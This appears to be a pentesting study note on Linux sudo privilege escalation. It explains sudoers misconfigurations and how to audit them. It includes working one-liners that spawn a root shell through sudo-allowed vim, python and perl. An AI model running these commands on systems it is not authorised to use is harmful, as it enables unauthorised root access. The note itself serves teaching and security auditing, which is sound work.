# Sudo Privilege Escalation

Sudo privilege escalation occurs when users exploit sudo command misconfigurations or vulnerabilities to execute commands with elevated privileges, often root, beyond their intended scope. Attackers leverage weaknesses in sudoers file configurations or environment abuses to gain full control over a target system.

## sudoers File Structure \& Permissions

- The sudoers file `/etc/sudoers` defines sudo permissions:

```bash
[user] [host]=[(run-as-user:group)] [command-list]
```

- File ownership and permissions:

```bash
ls -lh /etc/sudoers
```

- allowing only root to read or edit.

```bash
-r--r-----  root:root
```

- Command aliases (`Cmnd_Alias`) simplify managing allowed commands.


## Key Indicators of Sudo Misconfiguration

- **NOPASSWD**: Commands allowed without password prompt.
- Allowed **interactive shells** (bash, sh, zsh, vim, python, perl).
- Allowed commands enabling file manipulation (`cp`, `mv`, `chmod`, `chown`).
- Wildcards (*) or broad paths for commands.
- Environment variable control, e.g., `sudo EDITOR=vim`.

## Example sudoers Entries and Risks

```bash
Cmnd_Alias ARMOUR_CMND = /bin/bash, /usr/bin/vim, /usr/bin/python, /usr/bin/perl

armour ALL=(ALL:ALL) NOPASSWD: ARMOUR_CMND
```

This allows user `armour` to run shells and scripting languages without password, enabling easy root shell spawn.


## Common Exploitation Techniques

- Running allowed interactive shells to spawn root shell:

```bash
sudo vim -c ':!bash'
```

- Using scripting languages to execute shell:

```bash
sudo python -c 'import os; os.system("/bin/bash")'
```

```bash
sudo perl -e 'exec "/bin/bash";'
```

- Abusing allowed file manipulation commands to overwrite sensitive files.
- Utilizing `sudo --user=otheruser` to impersonate other privileged users.

## Summary Table

| Aspect | Description | Risk if Misconfigured |
| :-- | :-- | :-- |
| NOPASSWD | No password required | Easy unauthorized command execution |
| Interactive Shells | bash, vim, python, perl, etc. | Direct root shell spawn |
| File manipulation | cp, mv, chmod, chown | System tampering and privilege gain |
| Wildcards in commands | Use of `*` or broad file paths | Unintended command execution |
| Environment control | Variables like EDITOR, LD_PRELOAD | Bypass sudo restrictions |

SUDO privilege escalation occurs when users exploit misconfigurations in the sudoers file or sudo environment to run commands with elevated privileges beyond what was intended. Understanding and carefully auditing the sudoers file and sudo permissions are critical to preventing such escalation.

## Basic Commands to Detect SUDO Misconfigurations

- List allowed sudo privileges for current user:

```bash
sudo -l
```

- Edit sudoers safely with visudo:

```bash
sudo visudo
```

- Check group memberships for sudo or wheel groups:

```bash
groups
```

```bash
getent group wheel
```

## Related
- [Linux Privilege Escalation](../README.md) — parent MOC for all Linux privesc techniques
- [LD_PRELOAD Privilege Escalation via Misconfigured sudo](LD_PRELOAD-Privilege-Escalation-via-Misconfigured-sudo.md) — sibling: exploiting LD_PRELOAD when `env_keep+=LD_PRELOAD` appears in sudoers
- [Spawning Root Access via Sudo Privilege Escalation](Spawning-Root-Access-via-Sudo-Privilege-Escalation.md) — sibling: concrete root-shell spawning via sudo-allowed binaries (GTFOBins)
- [Sudo Custom binaries scripts Privilege Escalation](Sudo-Custom-binaries-scripts-Privilege-Escalation.md) — sibling: abusing custom scripts or binaries listed in the sudoers file
- [SUID Privilege Escalation](../Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md) — alternative Linux privesc path when sudo misconfiguration is not present
